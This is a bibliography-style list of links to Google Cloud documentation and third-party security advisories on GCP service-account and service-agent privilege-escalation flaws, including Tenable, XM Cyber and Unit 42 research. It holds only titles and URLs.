- Google Cloud — Manage security baseline / restrict service accounts (`iam.managed.disableServiceAccountKeyCreation`) — https://cloud.google.com/organization-policy/restrict-service-accounts
- Google Cloud — Create and delete service account keys / service account impersonation — https://cloud.google.com/iam/docs/keys-create-delete · https://cloud.google.com/iam/docs/service-account-impersonation
- Tenable Research — ImageRunner (Cloud Run), TRA-2025-04 — https://www.tenable.com/blog/imagerunner-a-privilege-escalation-vulnerability-impacting-gcp-cloud-run
- Tenable Research — ConfusedFunction (Cloud Functions → Cloud Build default SA), TRA-2024-20 — https://www.tenable.com/blog/confusedfunction-a-privilege-escalation-vulnerability-impacting-gcp-cloud-functions
- Tenable Research — ConfusedComposer (Cloud Composer), TRA-2025-03 — https://www.tenable.com/blog/confusedcomposer-a-privilege-escalation-vulnerability-impacting-gcp-composer
- Tenable Research — Eventarc PE to service agent, TRA-2026-15 — https://www.tenable.com/security/research/tra-2026-15
- Tenable Research — Cloud Monitoring PE to Cloud Run (`run.routes.invoke`), TRA-2026-05 — https://www.tenable.com/security/research/tra-2026-05
- Tenable Research — Apigee PE to service agent, TRA-2026-59 — https://www.tenable.com/security/research/tra-2026-59
- Tenable Research — Dialogflow service-agent token leak, TRA-2025-48 — https://www.tenable.com/security/research/tra-2025-48
- Tenable Research — Vertex AI Workbench cross-tenant takeover, TRA-2026-10 — https://www.tenable.com/security/research/tra-2026-10
- Tenable — The default toxic combination of GCP Compute Engine instances (default SA + full scopes) — https://www.tenable.com/blog/the-default-toxic-combination-of-gcp-compute-engine-instances
- XM Cyber — "Double Agent": service-agent privilege escalation in Google Vertex AI — https://xmcyber.com/blog/double-agent-service-agent-privilege-escalation-in-google-vertex-ai/
- Palo Alto Unit 42 — Server-side request forgery and cloud metadata exposure (v1 header enforcement, legacy-API note) — https://unit42.paloaltonetworks.com/server-side-request-forgery-exposes-data-of-technology-industrial-and-media-organizations/
